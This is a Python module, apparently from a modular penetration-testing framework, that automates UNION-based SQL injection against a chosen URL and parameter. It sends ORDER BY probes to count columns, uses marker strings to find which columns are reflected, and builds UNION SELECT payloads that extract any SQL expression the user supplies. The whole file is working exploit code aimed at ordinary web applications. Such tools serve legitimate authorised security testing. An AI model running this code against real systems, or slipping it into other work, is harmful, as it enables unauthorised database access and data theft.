from core.utils import print_info, print_ok, print_warn
from modules.base import BaseModule

class Module(BaseModule):
    full_name = "scan/sqli_union"
    description = "UNION-based SQLi: column count + data extraction"
    kind = "scan"
    default_options = {
        "URL":         {"value": "", "required": True,  "desc": "Target URL"},
        "PARAM":       {"value": "", "required": True,  "desc": "Param to test"},
        "LOCATION":    {"value": "", "required": False, "desc": "GET|POST|COOKIE|HEADER"},
        "METHOD":      {"value": "GET", "required": False, "desc": "GET|POST"},
        "POST_DATA":   {"value": "", "required": False, "desc": "POST body"},
        "COOKIE":      {"value": "", "required": False, "desc": "Cookie"},
        "MAX_COLUMNS": {"value": "10", "required": False, "desc": "Max columns"},
        "EXTRACT":     {"value": "", "required": False, "desc": "SQL expression to extract (optional)"},
    }

    def run(self):
        inj = self.make_injector()
        max_cols = int(self._get("MAX_COLUMNS", "10"))
        cols = self._find_cols(inj, max_cols)
        if not cols:
            print_warn("Could not determine column count"); return
        print_ok(f"Column count: {cols}")

        visible = self._find_visible(inj, cols)
        if not visible:
            print_warn("No visible reflection columns"); return
        print_ok(f"Visible columns: {visible}")
        self.session_manager.add_finding(
            self.full_name, inj.url, inj.param,
            f"UNION {cols} cols", f"visible={visible}", "union"
        )

        extract = self._get("EXTRACT", "").strip()
        if extract:
            print_info(f"Extracting expression: {extract}")
            payload = self._build_extract(inj, cols, visible[0], extract)
            resp = inj.fire(self.client, payload)
            print_ok(f"Response length: {resp['length']}")
            print_info(f"Body excerpt: {resp['body'][:400]}")

    def _build_extract(self, inj, cols, visible_col, expr):
        parts = ["NULL"] * cols
        parts[visible_col - 1] = expr
        return inj.wrap(f" UNION SELECT {','.join(parts)}")

    def _find_cols(self, inj, max_cols):
        for n in range(1, max_cols + 1):
            payload = inj.wrap(f" ORDER BY {n}")
            resp = inj.fire(self.client, payload)
            if resp["status"] >= 500 or "error" in resp["body"].lower() or resp["status"] == 0:
                return n - 1 if n > 1 else None
        return max_cols

    def _find_visible(self, inj, cols):
        markers = [f"SQLBAT_{i}_END" for i in range(1, cols + 1)]
        payload = inj.wrap(" UNION SELECT " + ",".join(f"'{m}'" for m in markers))
        resp = inj.fire(self.client, payload)
        body = resp["body"]
        return [i for i, m in enumerate(markers, 1) if m in body]
